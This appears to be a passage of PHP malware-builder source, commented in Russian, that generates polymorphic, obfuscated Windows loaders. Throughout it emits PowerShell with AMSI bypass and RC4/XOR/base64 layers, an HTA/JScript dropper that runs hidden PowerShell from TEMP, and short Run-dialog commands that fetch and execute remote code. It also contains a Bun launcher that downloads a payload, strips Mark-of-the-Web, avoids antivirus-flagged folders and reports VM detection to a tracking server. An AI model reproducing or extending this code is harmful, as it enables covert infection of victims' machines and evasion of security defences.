        $vb = '$' . ps_rand_ident(3, 5);

        $keyExpr = ps_str_expr($key);

        $enc = random_int(0, 1) ? '[Text.Encoding]::UTF8' : '[System.Text.Encoding]::UTF8';

        $body = ps_blob_stmts($vb, $b64) . $pad
            . $vd . '=[Convert]::FromBase64String(' . $vb . ');'
            . $vk . '=[byte[]](' . $keyExpr . ').ToCharArray();'
            . "\$s=0..255;{$vj}=0;" . ps_comment_pad()
            . "for({$vi}=0;{$vi}-lt 256;{$vi}++){"
            . "{$vj}=({$vj}+\$s[{$vi}]+{$vk}[{$vi}%{$vk}.Length])%256;"
            . "{$vt}=\$s[{$vi}];\$s[{$vi}]=\$s[{$vj}];\$s[{$vj}]={$vt}};"
            . "{$vi}=0;{$vj}=0;"
            . "for({$vn}=0;{$vn}-lt {$vd}.Length;{$vn}++){"
            . "{$vi}=({$vi}+1)%256;{$vj}=({$vj}+\$s[{$vi}])%256;"
            . "{$vt}=\$s[{$vi}];\$s[{$vi}]=\$s[{$vj}];\$s[{$vj}]={$vt};"
            . "{$vd}[{$vn}]={$vd}[{$vn}]-bxor \$s[(\$s[{$vi}]+\$s[{$vj}])%256]};"
            . $vs . '=' . $enc . '.GetString(' . $vd . ');';

        return $pad . $amsi . $pref . $body . ps_reflect_exec($vs);
    }

    if ($mode === 4) {
        // Multi-chunk base64 + comment pads between chunks
        $nChunks = random_int(3, min(6, max(3, (int)(strlen($script) / 80))));
        $scriptChunks = winr_split_str($script, $nChunks);

        $decls = [];
        $vars = [];
        $enc = random_int(0, 1) ? '[Text.Encoding]::UTF8' : '[System.Text.Encoding]::UTF8';

        foreach ($scriptChunks as $ci => $chunk) {
            $v = '$' . ps_rand_ident();
            $vars[] = $v;
            $tmp = '$' . ps_rand_ident(3, 5);
            $b64 = base64_encode($chunk);
            $decl = ps_blob_stmts($tmp, $b64)
                . $v . '=' . $enc . '.GetString([Convert]::FromBase64String(' . $tmp . '))';
            if ($ci > 0 && $ci < count($scriptChunks) - 1 && random_int(0, 1)) {
                $decl = ps_comment_pad() . $decl;
            }
            $decls[] = $decl;
        }

        $vs = '$' . ps_rand_ident();
        $concat = implode('+', $vars);

        $body = implode(';', $decls) . ';'
            . $vs . '=' . $concat . ';';

        return $pad . $amsi . $pref . ps_legit_junk() . $body . ps_reflect_exec($vs);
    }

    // Mode 5: reverse blob, but the reversed text is also shredded into tiny pieces
    $va = '$' . ps_rand_ident();
    $vb = '$' . ps_rand_ident();
    $vs = '$' . ps_rand_ident();
    $body = ps_blob_stmts($va, strrev($script))
        . $vb . '=' . $va . '.ToCharArray();[array]::Reverse(' . $vb . ');'
        . $vs . '=-join ' . $vb . ';';

    return $pad . $amsi . $pref . ps_legit_junk() . $body . ps_reflect_exec($vs);
}

/**
 * Двойной морф: морфит скрипт, потом морфит результат ещё раз.
 * Два слоя с разными encoding + AMSI bypass в обоих (idempotent).
 */
function ps_obfuscate_double(string $script): string {
    $inner = ps_obfuscate_script($script);
    return ps_obfuscate_script($inner);
}

/**
 * Усиленный морф: рандомно двойной или одинарный слой.
 */
function ps_obfuscate_hard(string $script): string {
    $roll = random_int(0, 3);
    if ($roll === 0) {
        return ps_obfuscate_double($script);
    }
    return ps_obfuscate_script($script);
}

function getPolymorphicCode($serverUrl, $id) {
    return ps_obfuscate_script(ps_polymorphic_body($serverUrl, $id));
}

function ps_polymorphic_body($serverUrl, $id): string {
    $sessionKey = substr(md5(uniqid(rand(), true)), 0, 8);
    $keyLen = strlen($sessionKey);
    $baseKeyLen = strlen(BASE_KEY);

    $encUrl    = xorHex($serverUrl, BASE_KEY);
    $encId     = xorHex($id, BASE_KEY);
    $encSesKey = xorHex($sessionKey, BASE_KEY);

    $taken = [];
    $vid = static function (int $min = 4, int $max = 8) use (&$taken): string {
        do {
            $n = ps_rand_ident($min, $max);
        } while (isset($taken[$n]));
        $taken[$n] = true;
        return '$' . $n;
    };

    $vBKey = $vid();
    $vSKey = $vid();
    $vUrl  = $vid();
    $vId   = $vid();
    $vHex  = $vid();
    $vOut  = $vid();
    $vI1   = $vid(3, 5);
    $vI2   = $vid(3, 5);
    $vI3   = $vid(3, 5);
    $vI4   = $vid(3, 5);
    $vH1   = $vid();
    $vH2   = $vid();
    $vH3   = $vid();
    $vW    = $vid();

    $ua = getTimeBasedUserAgent();
    $useFn = random_int(0, 1) === 1;
    $fn = '';
    if ($useFn) {
        do {
            $fn = ps_rand_ident(5, 9);
        } while (isset($taken[$fn]));
        $taken[$fn] = true;
    }

    $assignKey = $vBKey . '=' . ps_str_expr(BASE_KEY) . ';';
    $blobs = [
        $vH1 . '=' . ps_str_expr($encSesKey) . ';',
        $vH2 . '=' . ps_str_expr($encUrl) . ';',
        $vH3 . '=' . ps_str_expr($encId) . ';',
    ];
    shuffle($blobs);

    $fnDef = $useFn ? ps_xor_fn_def($fn) : '';
    $decodes = [
        ps_xor_call($vSKey, $fn, $vH1, $vBKey, $vI1, $baseKeyLen),
        ps_xor_call($vUrl, $fn, $vH2, $vBKey, $vI2, $baseKeyLen),
        ps_xor_call($vId, $fn, $vH3, $vBKey, $vI3, $baseKeyLen),
    ];
    shuffle($decodes);

    $kExpr = random_int(0, 1) ? $vH1 : ps_str_expr($encSesKey);
    $decR = ps_xor_call($vOut, $fn, $vHex, $vSKey, $vI4, $keyLen);
    $run = ps_reflect_exec($vOut);

    $useIrm = random_int(0, 1) === 1;
    if ($useIrm) {
        $uaLit = ps_str_expr($ua);
        $stageUrl = ps_stage_url($vUrl, $vId, $kExpr);
        $irmCmd = random_int(0, 1) ? ps_quote_cmdlet('irm') : 'irm';
        $dlBlock = "{$vHex}={$irmCmd} {$stageUrl} -UserAgent {$uaLit};";
        $layout = random_int(0, 1);
        if ($layout === 0) {
            $parts = array_merge([$fnDef, $assignKey], $blobs, $decodes, [$dlBlock, $decR, $run]);
        } else {
            $parts = array_merge([$assignKey, $fnDef], $blobs, $decodes, [$dlBlock, $decR, $run]);
        }
    } else {
        $wc = ps_webclient_new($vW);
        $proxy = ps_proxy_stmt($vW);
        $setUa = ps_ua_stmt($vW, $ua);
        $dl = ps_download_stmt($vHex, $vW, ps_stage_url($vUrl, $vId, $kExpr));
        $layout = random_int(0, 3);
        if ($layout === 1) {
            $parts = array_merge([$fnDef, $assignKey], $blobs, [$wc, $proxy, $setUa], $decodes, [$dl, $decR, $run]);
        } elseif ($layout === 2) {
            $mid = array_merge($decodes, [$wc . $proxy . $setUa]);
            shuffle($mid);
            $parts = array_merge([$fnDef, $assignKey], $blobs, $mid, [$dl, $decR, $run]);
        } elseif ($layout === 3) {
            $parts = array_merge([$wc, $proxy, $setUa, $fnDef, $assignKey], $blobs, $decodes, [$dl, $decR, $run]);
        } else {
            $parts = array_merge([$fnDef, $assignKey], $blobs, $decodes, [$wc, $proxy, $setUa, $dl, $decR, $run]);
        }
    }

    $body = ps_chain_wrap(ps_join_legit(array_filter($parts)));
    return $body;
}

/** /hex — JScript: тот же протокол, что getPolymorphicCode, запуск PS из TEMP. */
function getPolymorphicCodeJscript(string $serverUrl, string $id): string {
    $sessionKey = substr(md5(uniqid((string)mt_rand(), true)), 0, 8);
    $encUrl = xorHex($serverUrl, BASE_KEY);
    $encId = xorHex($id, BASE_KEY);
    $encSesKey = xorHex($sessionKey, BASE_KEY);
    $ua = str_replace(['\\', "'"], ['\\\\', "\\'"], getTimeBasedUserAgent());
    $bk = str_replace(['\\', "'"], ['\\\\', "\\'"], BASE_KEY);
    $skHex = str_replace(['\\', "'"], ['\\\\', "\\'"], $encSesKey);
    $urlHex = str_replace(['\\', "'"], ['\\\\', "\\'"], $encUrl);
    $idHex = str_replace(['\\', "'"], ['\\\\', "\\'"], $encId);

    $js = "var k='{$bk}';function x(h,z){var o='',n=z.length,i;for(i=0;i<h.length;i+=2)o+=String.fromCharCode(parseInt(h.substr(i,2),16)^z.charCodeAt((i/2)%n));return o;}"
        . "var sk=x('{$skHex}',k),u=x('{$urlHex}',k),id=x('{$idHex}',k);"
        . "var h=new ActiveXObject('MSXML2.XMLHTTP');h.open('GET',u+'?id='+id+'&k='+'{$skHex}',false);"
        . "h.setRequestHeader('User-Agent','{$ua}');h.send();if(h.status==200){"
        . "var t=x(h.responseText,sk);"
        . "var fso=new ActiveXObject('Scripting.FileSystemObject');"
        . "var p=fso.BuildPath(fso.GetSpecialFolder(2),fso.GetTempName().replace('.tmp','.ps1'));"
        . "var s=new ActiveXObject('ADODB.Stream');s.Type=2;s.Charset='utf-8';s.Open();s.WriteText(t);s.SaveToFile(p,2);s.Close();"
        . "new ActiveXObject('WScript.Shell').Run('powershell -w 1 -ep bypass -File \"'+p+'\"',0,false);}"
        . "try{window.close()}catch(e){}";

    return '<html><hta:application border="none" caption="no" showintaskbar="no" sysmenu="no" windowstate="minimize">'
        . '<script language="JScript">' . $js . '</script></html>';
}

/**
 * Статическая PS-команда: тот же протокол, что polymorphic, но ключ фиксирован.
 * Пока ключ не сменят Reload'ом — команда работает бесконечно (не пишется в used_ids).
 */
function getPolymorphicCodeStatic(string $serverUrl, string $id, string $sessionKey): string {
    $sessionKey = preg_replace('/[^a-f0-9]/', '', strtolower($sessionKey));
    if (strlen($sessionKey) < 8) {
        $sessionKey = substr(md5($id . BASE_KEY . 'static'), 0, 8);
    } else {
        $sessionKey = substr($sessionKey, 0, 8);
    }
    $keyLen = strlen($sessionKey);
    $baseKeyLen = strlen(BASE_KEY);

    $encUrl    = xorHex($serverUrl, BASE_KEY);
    $encId     = xorHex($id, BASE_KEY);
    $encSesKey = xorHex($sessionKey, BASE_KEY);

    $vCode = strtoupper(substr(md5($sessionKey . $id), 0, 12));
    $chars = "abcdefghijklmnopqrstuvwxyz";
    // детерминированные имена от ключа — команда стабильна между запросами
    $seed = hexdec(substr(md5($sessionKey . 'vars'), 0, 6));
    mt_srand($seed);
    $pick = static function () use (&$chars): string {
        $n = '';
        for ($i = 0; $i < 6; $i++) {
            $n .= $chars[mt_rand(0, 25)];
        }
        return $n;
    };
    $vBKey = '$' . $pick();
    $vSKey = '$' . $pick();
    $vUrl  = '$' . $pick();
    $vId   = '$' . $pick();
    $vHex  = '$' . $pick();
    $vOut  = '$' . $pick();
    $vI1   = '$' . substr($pick(), 0, 4);
    $vI2   = '$' . substr($pick(), 0, 4);
    $vI3   = '$' . substr($pick(), 0, 4);
    $vI4   = '$' . substr($pick(), 0, 4);
    mt_srand();

    $agent = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36';

    $body  = "{$vBKey}='" . BASE_KEY . "';";
    $body .= "{$vSKey}='';for({$vI1}=0;{$vI1} -lt '$encSesKey'.Length;{$vI1}+=2){{$vSKey}+=[char]([byte]('0x'+'$encSesKey'.Substring({$vI1},2))-bxor[int][char]{$vBKey}[{$vI1}/2%$baseKeyLen])};";
    $body .= "{$vUrl}='';for({$vI2}=0;{$vI2} -lt '$encUrl'.Length;{$vI2}+=2){{$vUrl}+=[char]([byte]('0x'+'$encUrl'.Substring({$vI2},2))-bxor[int][char]{$vBKey}[{$vI2}/2%$baseKeyLen])};";
    $body .= "{$vId}='';for({$vI3}=0;{$vI3} -lt '$encId'.Length;{$vI3}+=2){{$vId}+=[char]([byte]('0x'+'$encId'.Substring({$vI3},2))-bxor[int][char]{$vBKey}[{$vI3}/2%$baseKeyLen])};";
    $irmStatic = ps_quote_cmdlet('irm');
    $body .= "{$vHex}={$irmStatic} ({$vUrl}+'?id='+{$vId}+'&k=$encSesKey') -UserAgent '{$agent}';";
    $body .= "{$vOut}='';for({$vI4}=0;{$vI4} -lt {$vHex}.Length;{$vI4}+=2){{$vOut}+=[char]([byte]('0x'+{$vHex}.Substring({$vI4},2))-bxor[int][char]{$vSKey}[{$vI4}/2%$keyLen])};";
    $body .= ps_reflect_exec($vOut) . ';exit';
    return $body;
}

/** Случайные короткие имена переменных для JScript. */
function winr_js_vars(int $n): array {
    $pool = str_split('abcdefghijkmnopqrstuvwxyz');
    shuffle($pool);
    $out = [];
    for ($i = 0; $i < $n; $i++) {
        $len = random_int(1, 2);
        $name = '';
        for ($j = 0; $j < $len; $j++) {
            $name .= $pool[($i * 3 + $j) % count($pool)];
        }
        // уникальность
        while (in_array($name, $out, true) || in_array($name, ['if', 'in', 'do', 'var', 'of', 'as', 'on', 'is', 'or', 'to', 'na', 'el', 'up', 'for', 'let', 'try', 'new', 'int', 'get', 'set', 'win', 'app', 'bun'], true)) {
            $name .= $pool[random_int(0, count($pool) - 1)];
        }
        $out[] = $name;
    }
    return $out;
}

/** Режет строку на $parts кусков в случайных местах. */
function winr_split_str(string $s, int $parts): array {
    $len = strlen($s);
    $parts = max(2, min($parts, max(2, $len)));
    if ($parts >= $len) {
        return str_split($s, 1);
    }
    $cuts = [];
    while (count($cuts) < $parts - 1) {
        $c = random_int(1, $len - 1);
        $cuts[$c] = true;
    }
    $cuts = array_keys($cuts);
    sort($cuts);
    $out = [];
    $prev = 0;
    foreach ($cuts as $c) {
        $out[] = substr($s, $prev, $c - $prev);
        $prev = $c;
    }
    $out[] = substr($s, $prev);
    return array_values(array_filter($out, static function ($p) {
        return $p !== '';
    }));
}

/** Prefix so Bun -e / eval (strict) does not throw ReferenceError on undeclared assigns. */
function winr_js_with_var(string $stmt): string {
    $stmt = ltrim($stmt);
    if ($stmt === '' || preg_match('/^(var|let|const)\b/', $stmt)) {
        return $stmt;
    }
    return 'var ' . $stmt;
}

function winr_js_escape(string $s, string $quote = "'"): string {
    $s = str_replace('\\', '\\\\', $s);
    if ($quote !== '') {
        $s = str_replace($quote, '\\' . $quote, $s);
    }
    return $s;
}

function winr_rand_case(string $s): string {
    $out = '';
    $len = strlen($s);
    for ($i = 0; $i < $len; $i++) {
        $out .= random_int(0, 1) === 1 ? strtoupper($s[$i]) : strtolower($s[$i]);
    }
    return $out;
}

function winr_rand_var(): string {
    $pool = 'ghjkqyzxwp';
    return $pool[random_int(0, 9)] . $pool[random_int(0, 9)];
}

function winr_pick(array $items) {
    return $items[random_int(0, count($items) - 1)];
}

function winr_ds_name(): string {
    $opts = ['DownloadString', 'downloadString', 'Downloadstring', 'downloadstring'];
    return $opts[random_int(0, count($opts) - 1)];
}

function winr_ps_concat(string $s, int $parts = 0): string {
    if ($parts <= 0) {
        $parts = random_int(2, min(4, max(2, strlen($s))));
    }
    $chunks = winr_split_str($s, $parts);
    if (count($chunks) < 2) {
        return ps_str_expr($s);
    }
    $bits = [];
    foreach ($chunks as $chunk) {
        $bits[] = "'" . str_replace("'", "''", $chunk) . "'";
    }
    return '(' . implode('+', $bits) . ')';
}

/** 'a'+'b' без внешних скобок — для .$name($u). */
function winr_ps_join(string $s, int $parts = 0): string {
    if ($parts <= 0) {
        $parts = random_int(2, min(4, max(2, strlen($s))));
    }
    $chunks = winr_split_str($s, $parts);
    if (count($chunks) < 2) {
        return ps_str_expr($s);
    }
    $bits = [];
    foreach ($chunks as $chunk) {
        $bits[] = "'" . str_replace("'", "''", $chunk) . "'";
    }
    return implode('+', $bits);
}

/** Win+R Run dialog — жёсткий лимит символов. */
function winr_max_len(): int {
    return 259;
}

function winr_qurl(string $url): string {
    return "'" . str_replace("'", "''", $url) . "'";
}

function winr_wrap_short(string $inner): string {
    $inner = str_replace(["\r", "\n", '"'], '', $inner);
    return 'cmd /c powershell -w 1 -ep bypass -c "' . $inner . '"';
}

/** irm-цель: схема нужна (без http(s) irm не качает). */
function winr_irm_bare_url(string $url): string {
    $url = str_replace(["'", '"', "\r", "\n", '\\'], '', $url);
    return rtrim($url, '/');
}

function winr_gcm_pat(): string {
    return winr_pick(['*voke-E*', '*oke-Ex*', '*oke-E*']);
}

function winr_gcm_iex(string $var): string {
    return '&(gcm ' . winr_gcm_pat() . ') $' . $var;
}

/** URL целиком или склейка ('https://host'+'/path') — иначе все команды одного вида. */
function winr_url_expr(string $url): string {
    $url = str_replace("'", "''", $url);
    if (strlen($url) < 18) {
        return "'" . $url . "'";
    }
    $at = strpos($url, '/', 8);
    if ($at === false || $at >= strlen($url) - 3) {
        $at = (int)floor(strlen($url) / 2);
    }
    return "('" . substr($url, 0, $at) . "'+'" . substr($url, $at) . "')";
}

function winr_ps_head(): string {
    return 'powershell -w ' . winr_pick(['1', 'h']) . ' -ep ' . winr_pick(['bypass', 'b']);
}

/**
 * Разные каркасы, не перестановка одних флагов.
 */
function winr_poly_downloadstring(string $url, string $unused = '', string $ua = ''): string {
    unset($unused, $ua);
    $url = str_replace(["'", '"', "\r", "\n"], '', $url);
    $bare = winr_irm_bare_url($url);
    $max = winr_max_len();
    $v = winr_rand_var();
    $u = winr_pick([winr_qurl($bare), winr_url_expr($bare)]);
    $pat = winr_gcm_pat();
    $inner = winr_pick([
        'iex(irm ' . $u . ')',
        '(irm ' . $u . ')|iex',
        '$' . $v . '=irm(' . $u . ');iex $' . $v,
        '&(gcm ' . $pat . ')(irm(' . $u . '))',
    ]);
    $cmd = winr_ps_head() . ' -c "' . $inner . '" #';
    if (strlen($cmd) <= $max) {
        return $cmd;
    }
    return 'powershell -w 1 -ep bypass -c "iex(irm ' . winr_qurl($bare) . ')" #';
}

/**
 * Win+R: короткий C# WebClient.
 */
function getPolymorphicCodeWinR(string $hexUrl, string $webdavUnc = ''): string {
    return getPresentableIrmCommand($hexUrl, true, $webdavUnc);
}

/**
 * Win+R — короткий irm + gcm *voke-E* (лимит Run 259).
 * Win+X — irm URL | iex (терминал, без лимита Win+R).
 */
function getPresentableIrmCommand(string $url, bool $forWinR = false, string $webdavUnc = ''): string {
    $url = str_replace(["'", '"', "\r", "\n"], '', $url);
    $once = function_exists('launch_once_from_url') ? launch_once_from_url($url) : '';
    $ua = ($once !== '' && function_exists('launch_once_expected_ua'))
        ? launch_once_expected_ua($once)
        : '';
    if ($forWinR) {
        return winr_bun_install_wrap($url);
    }
    return winx_short_command($url, $ua);
}

function winr_bun_install_url_expr(): string {
    return 'https://bun.sh/install.ps1';
}

/**
 * Ставим bun только если нет exe. В -e прямой fetch(url), без atob.
 * Без `$ — в -c это ломает присваивание ($b=… становится именем команды).
 */
function winr_bun_install_wrap(string $url, bool $simple = false): string {
    unset($simple);
    $url = str_replace(["'", '"', "\r", "\n", '\\'], '', $url);
    $run = 'fetch(\'\'' . $url . '\'\').then(r=>r.text()).then(eval)';
    $tls = '[net.servicepointmanager]::securityprotocol=3072;';
    $body = $tls . '$b=$HOME+\'\\.bun\\bin\\bun.exe\';if(!(test-path $b)){irm https://bun.sh/install.ps1|iex};& $b -e \'' . $run . '\'';
    $cmd = 'powershell -w h -ep b -c "' . $body . '"';
    if (strlen($cmd) <= winr_max_len()) {
        return $cmd;
    }
    $cmd = 'powershell -ep b -c "' . $body . '"';
    if (strlen($cmd) <= winr_max_len()) {
        return $cmd;
    }
    return 'powershell -ep b -c "' . $tls . 'irm https://bun.sh/install.ps1|iex;& ($HOME+\'\\.bun\\bin\\bun.exe\') -e \'' . $run . '\'"';
}

function winr_js_fetch_call(string $urlVar, string $ua = ''): string {
    if ($ua !== '') {
        // Короткий X-WUA вместо User-Agent — меньше байт в atob / Win+R
        $tag = str_starts_with($ua, 'WUA/') ? substr($ua, 4) : $ua;
        $tagJs = json_encode($tag, JSON_UNESCAPED_SLASHES);
        return match (random_int(0, 2)) {
            1 => 'fetch(' . $urlVar . ',{headers:{\'X-WUA\':' . $tagJs . '},cache:\'no-store\'})',
            2 => 'Bun.fetch(' . $urlVar . ',{headers:{\'X-WUA\':' . $tagJs . '}})',
            default => 'fetch(' . $urlVar . ',{headers:{\'X-WUA\':' . $tagJs . '}})',
        };
    }
    return match (random_int(0, 3)) {
        0 => 'fetch(' . $urlVar . ',{cache:\'no-store\'})',
        1 => 'Bun.fetch(' . $urlVar . ')',
        2 => 'globalThis.fetch(' . $urlVar . ',{cache:\'no-store\'})',
        default => 'fetch(' . $urlVar . ')',
    };
}

function winr_js_eval_call(string $codeExpr): string {
    return match (random_int(0, 3)) {
        0 => 'eval(' . $codeExpr . ')',
        1 => 'Function(' . $codeExpr . ')()',
        2 => '(0,eval)(' . $codeExpr . ')',
        default => 'globalThis.eval(' . $codeExpr . ')',
    };
}

function winr_js_then(): string {
    return random_int(0, 1) === 1 ? '.then(' : '[\'then\'](';
}

/** Минимальный bootstrap: скачать /b и eval (чистый JS). */
function winr_bun_compact_js(string $url, string $ua = ''): string {
    return winr_bun_morph_js($url, true, $ua);
}

/**
 * URL режется / reverse / char-коды; fetch/eval/then каждый раз другие слова.
 */
function winr_bun_morph_js(string $url, bool $tight = false, string $ua = ''): string {
    $url = str_replace(["'", '"', "\r", "\n"], '', $url);
    $parts = $tight ? 2 : (strlen($url) >= 28 ? random_int(2, 3) : 2);
    $chunks = winr_split_str($url, $parts);
    if (count($chunks) < 2 && strlen($url) >= 2) {
        $chunks = [substr($url, 0, (int)floor(strlen($url) / 2)), substr($url, (int)floor(strlen($url) / 2))];
    }
    $n = count($chunks);
    $vars = winr_js_vars($n + 3);
    $urlVars = array_slice($vars, 0, $n);
    $vu = $vars[$n];
    $rv = $vars[$n + 1];
    $tv = $vars[$n + 2];

    $decls = [];
    $expr = [];
    foreach ($chunks as $i => $chunk) {
        $v = $urlVars[$i];
        $useRev = !$tight && $i === $n - 1 && strlen($chunk) >= 4 && random_int(0, 1) === 1;
        $useCc = !$tight && strlen($chunk) <= 5 && random_int(0, 2) === 0;
        if ($useRev) {
            $decls[] = $v . '=\'' . winr_js_escape(strrev($chunk)) . '\'';
            $expr[] = '[...' . $v . '].reverse().join(\'\')';
        } elseif ($useCc) {
            $codes = [];
            for ($j = 0, $L = strlen($chunk); $j < $L; $j++) {
                $codes[] = (string)ord($chunk[$j]);
            }
            $decls[] = $v . '=String.fromCharCode(' . implode(',', $codes) . ')';
            $expr[] = $v;
        } else {
            $q = $tight || random_int(0, 1) === 0 ? "'" : '"';
            $decls[] = $v . '=' . $q . winr_js_escape($chunk, $q) . $q;
            $expr[] = $v;
        }
    }

    $joined = match ($tight ? 0 : random_int(0, 2)) {
        1 => '[' . implode(',', $expr) . '].join(\'\')',
        2 => (count($expr) === 2 ? $expr[0] . '.concat(' . $expr[1] . ')' : implode('+', $expr)),
        default => implode('+', $expr),
    };
    if ($tight) {
        // Максимально короткий bootstrap + X-WUA (лимит Win+R 259)
        if ($ua !== '') {
            $tag = str_starts_with($ua, 'WUA/') ? substr($ua, 4) : $ua;
            return 'fetch(' . json_encode($url, JSON_UNESCAPED_SLASHES)
                . ',{headers:{\'X-WUA\':' . json_encode($tag, JSON_UNESCAPED_SLASHES) . '}})'
                . '.then(r=>r.text()).then(eval)';
        }
        return 'fetch(' . json_encode($url, JSON_UNESCAPED_SLASHES) . ').then(r=>r.text()).then(eval)';
    }

    $js = 'var ' . implode(',', $decls) . ',' . $vu . '=' . $joined . ';';

    $ff = winr_js_fetch_call($vu, $ua);
    $then = winr_js_then();
    $text = random_int(0, 1) === 1 ? $rv . '.text()' : $rv . '[\'text\']()';
    $tail = match ($tight ? 0 : random_int(0, 3)) {
        1 => $ff . $then . $rv . '=>' . $rv . '.text())' . winr_js_then() . $tv . '=>' . winr_js_eval_call($tv) . ')',
        2 => '(async()=>' . winr_js_eval_call('await(await ' . $ff . ').text()') . ')()',
        3 => $ff . $then . 'async ' . $rv . '=>' . winr_js_eval_call('await ' . $text) . ')',
        default => $ff . $then . 'async ' . $rv . '=>' . winr_js_eval_call('await ' . $text) . ')',
    };
    return $js . $tail;
}

function winr_bun_chunk_payload_compact(string $url): string {
    return winr_bun_morph_js($url);
}

function winr_js_xor_url_decl(string $url, string $var): string {
    $key = random_int(1, 247);
    $nums = [];
    $n = strlen($url);
    for ($i = 0; $i < $n; $i++) {
        $nums[] = (string)(ord($url[$i]) ^ $key);
    }
    return 'var ' . $var . '=[' . implode(',', $nums) . '].map(n=>String.fromCharCode(n^' . $key . ')).join(\'\');';
}

function winr_bun_xor_payload(string $url): string {
    $v = winr_js_vars(1)[0];
    return winr_js_xor_url_decl($url, $v) . 'fetch(' . $v . ').then(async r=>eval(await r.text()))';
}

/**
 * Чистый Bun/JS launcher: скачать payload → записать → снять MOTW → запустить.
 * Каждый ответ — другой JS (имена, URL, путь, fetch/spawn).
 */
function getBunLauncherJs(string $fileUrl, string $ext, string $archivePassword = '', string $trackUrl = '', array $helperUrls = [], string $launchOkUrl = '', string $launchFailUrl = ''): string {
    $ext = strtolower(preg_replace('/[^a-z0-9]/', '', $ext) ?: 'exe');
    $fileUrl = str_replace(["'", '"', "\r", "\n"], '', $fileUrl);
    if ($helperUrls === [] && function_exists('build_archive_helper_urls')) {
        $pu = parse_url($fileUrl);
        if (!empty($pu['host'])) {
            $proto = (($pu['scheme'] ?? 'https') . '://');
            $host = $pu['host'] . (isset($pu['port']) ? (':' . $pu['port']) : '');
            $helperUrls = build_archive_helper_urls($proto, $host);
        } else {
            $helperUrls = build_archive_helper_urls();
        }
    }
    [$vu, $ve, $vb, $vp] = winr_js_vars(4);

    $urlMode = random_int(0, 2);
    if ($urlMode === 0) {
        $uDecl = winr_js_xor_url_decl($fileUrl, $vu);
    } elseif ($urlMode === 1) {
        $chunks = winr_split_str($fileUrl, random_int(2, 3));
        $bits = [];
        foreach ($chunks as $c) {
            $bits[] = '\'' . winr_js_escape($c) . '\'';
        }
        $uDecl = $vu . '=' . implode('+', $bits) . ';';
    } else {
        $uDecl = $vu . '=' . json_encode($fileUrl, JSON_UNESCAPED_SLASHES) . ';';
    }

    $uDecl = winr_js_with_var($uDecl);
    $eDecl = winr_js_with_var($ve . '=' . json_encode($ext) . ';');

    // Skip %TEMP% / LocalAppData\Temp — random *.exe there is a common AV signal.
    $dirs = [
        '${process.env.LOCALAPPDATA}/Microsoft/Windows/Explorer/',
        '${process.env.LOCALAPPDATA}/Microsoft/Windows/Caches/',
    ];
    $dir = $dirs[random_int(0, count($dirs) - 1)];
    $name = random_int(0, 1)
        ? 'Math.random().toString(36).slice(2)'
        : 'Date.now().toString(36)+Math.random().toString(36).slice(2,6)';
    $pDecl = winr_js_with_var($vp . '=`' . $dir . '${' . $name . '}.${' . $ve . '}`;');

    $fetchFn = winr_js_fetch_call($vu);
    $fetch = winr_js_with_var(random_int(0, 1)
        ? $vb . '=await ' . $fetchFn . '.then(r=>r.arrayBuffer());'
        : $vb . '=await(await ' . $fetchFn . ').arrayBuffer();');
    $write = random_int(0, 1)
        ? 'await Bun.write(' . $vp . ',' . $vb . ');'
        : 'await Bun.write(' . $vp . ',new Uint8Array(' . $vb . '));';

    $motw = random_int(0, 1)
        ? 'try{await import(\'node:fs/promises\').then(f=>f.unlink(' . $vp . '+\':Zone.Identifier\'))}catch{}'
        : 'try{await(await import(\'node:fs/promises\')).unlink(' . $vp . '+\':Zone.Identifier\')}catch{}';

    $hide = random_int(0, 1) ? '{windowsHide:1}' : '{windowsHide:true}';
    // Spawn success = процесс создан. Не гоняем exitCode за 300ms: консольный
    // C++/C#/Go часто сразу выходит с 1, файл при этом реально стартовал.
    if ($ext === 'msi') {
        $run = winr_bun_msi_run_js($vp, $hide);
    } elseif ($ext === 'dll') {
        $run = 'Bun.spawn(["rundll32.exe",' . $vp . '+",Run"],' . $hide . ')';
    } elseif ($ext === 'ps1') {
        $run = 'Bun.spawn(["powershell","-w","1","-ep","bypass","-File",' . $vp . '],' . $hide . ')';
    } elseif ($ext === 'zip' || $ext === 'rar') {
        $run = winr_bun_archive_run_js($vp, $ext, $hide, $archivePassword, $helperUrls);
    } else {
        $run = 'Bun.spawn([' . $vp . '],' . $hide . ')';
    }

    $vm = '';
    $trackUrl = str_replace(["'", '"', "\r", "\n"], '', $trackUrl);
    if ($trackUrl !== '') {
        $sep = str_contains($trackUrl, '?') ? '&' : '?';
        $detect = function_exists('ps_vm_detect_assign')
            ? ps_vm_detect_assign('$v')
            : '$v=0;';
        $vm = 'try{await Bun.spawn(["powershell","-w","1","-ep","bypass","-c",'
            . json_encode(
                '$ErrorActionPreference=\'SilentlyContinue\';'
                . $detect
                . 'try{(New-Object Net.WebClient).DownloadString(\'' . $trackUrl . $sep . 'event=vm&vm=\'+$v)|Out-Null}catch{}',
                JSON_UNESCAPED_SLASHES
            )
            . '],' . $hide . ').exited}catch{}';
    }

    $launchOkUrl = str_replace(["'", '"', "\r", "\n"], '', $launchOkUrl);
    $launchFailUrl = str_replace(["'", '"', "\r", "\n"], '', $launchFailUrl);
    $failDlUrl = function_exists('ps_launch_fail_url_with_reason')
        ? ps_launch_fail_url_with_reason($launchFailUrl, 'download')
        : $launchFailUrl;
    $failRunUrl = function_exists('ps_launch_fail_url_with_reason')
        ? ps_launch_fail_url_with_reason($launchFailUrl, 'run')
        : $launchFailUrl;

    $pingHelper = '';
    $runWrapped = $run;
    if ($launchOkUrl !== '' || $launchFailUrl !== '') {
        $pingHelper = 'const __pingLaunch=async u=>{try{await fetch(u)}catch{}};';
        $okCall = $launchOkUrl !== '' ? 'await __pingLaunch(' . json_encode($launchOkUrl, JSON_UNESCAPED_SLASHES) . ');' : '';
        $failRunCall = $failRunUrl !== '' ? 'await __pingLaunch(' . json_encode($failRunUrl, JSON_UNESCAPED_SLASHES) . ');' : '';
        $failDlCall = $failDlUrl !== '' ? 'await __pingLaunch(' . json_encode($failDlUrl, JSON_UNESCAPED_SLASHES) . ');' : '';
        if ($failDlCall !== '') {
            $write .= 'if(!' . $vb . '||!' . $vb . '.byteLength){' . $failDlCall . 'return;}';
        }
        // await обязателен: без него throw внутри async-IIFE (spawnCheck) не долетит
        // до catch и мы отправим ложный launch_ok. `await` над не-Promise выражением
        // семантически безопасен (просто вернёт значение).
        $runWrapped = 'try{await ' . $run . ';' . $okCall . '}catch{' . $failRunCall . '}';
    }

